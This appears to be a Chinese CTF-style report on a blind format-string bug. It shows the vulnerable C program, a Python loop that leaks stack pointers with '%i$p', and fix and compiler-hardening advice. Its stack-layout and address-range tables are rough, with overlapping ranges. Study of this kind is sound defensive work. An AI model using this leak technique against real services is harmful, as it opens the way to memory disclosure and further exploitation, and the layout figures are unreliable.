# blind_fmt_stack 盲注格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | blind |
| 架构 | amd64 (64位) |
| 漏洞类型 | 盲注格式化字符串漏洞 - 栈泄露 |
| 安全保护 | Partial RELRO, No Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 中等 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序在无限循环中读取用户输入并直接传递给`printf`函数。没有提供二进制文件，需要通过盲注技术遍历栈偏移，泄露栈上的敏感信息。

### 2.2 源代码分析

```c
#include <stdio.h>
int main() {
  char input[128];
  while (1) {
    read(0, input, 128);
    printf(input);  // 漏洞点
    fflush(stdout);
  }
  return 0;
}
```

### 2.3 漏洞成因

程序未对用户输入进行过滤，直接将其作为`printf`的格式字符串参数，且可以无限次触发漏洞。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

## 4. 栈泄露技术

### 4.1 偏移遍历

```python
def leak_pointer(offset):
    payload = f'%{offset}$p'
    sh.sendline(payload)
    data = sh.recvuntil('\n', drop=True)
    if data.startswith('0x'):
        return int(data, 16)
    return None
```

### 4.2 地址类型识别

| 地址范围 | 类型 | 用途 |
|---------|------|------|
| 0x7fff00000000 - 0x7fffffffffff | 栈地址 | 计算栈位置 |
| 0x7f0000000000 - 0x7fffffffffff | libc地址 | 计算libc基址 |
| 0x400000 - 0x500000 | 程序地址 | 计算程序基址 |

### 4.3 利用策略

1. **遍历栈偏移**: 使用`%{i}$p`遍历不同偏移
2. **分析泄露数据**: 识别地址类型
3. **构造利用链**: 根据泄露的信息进行进一步利用

## 5. 64位栈布局

```
偏移    内容
----    ----
1-5     寄存器参数 (RDI, RSI, RDX, RCX, R8, R9)
6-10    格式化字符串区域
10-30   局部变量
30-50   saved RBP, 返回地址
40-100  libc地址
```

## 6. 漏洞验证

### 6.1 PoC

```python
# 遍历栈偏移
for i in range(1, 50):
    payload = f'%{i}$p'
    sh.sendline(payload)
    data = sh.recvuntil('\n', drop=True)
    if data.startswith('0x'):
        addr = int(data, 16)
        print(f"偏移{i}: {hex(addr)}")
```

### 6.2 预期结果

泄露栈上的各种地址，可用于后续利用。

## 7. 泄露数据分析

### 7.1 libc地址泄露

找到0x7f开头的地址后，可以使用LibcSearcher确定libc版本。

### 7.2 栈地址泄露

找到0x7fff开头的地址后，可以计算返回地址位置。

### 7.3 Canary泄露

如果程序有Canary保护，可以通过特定偏移泄露Canary值。

## 8. 影响范围

- 可以泄露栈上的敏感数据
- 可以泄露libc地址用于进一步利用
- 可以泄露返回地址用于ROP攻击

## 9. 修复建议

### 9.1 代码修复

```c
// 修复前
printf(input);

// 修复后
printf("%s", input);
```

### 9.2 编译选项

```bash
# 启用更多安全保护
gcc -Wl,-z,relro,-z,now -fstack-protector-strong -o blind blind.c
```

## 10. 参考资料

- [Blind Format String Attack](https://www.ctfrecipes.com/pwn/stack-exploitation/arbitrary-memory-read/)
- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
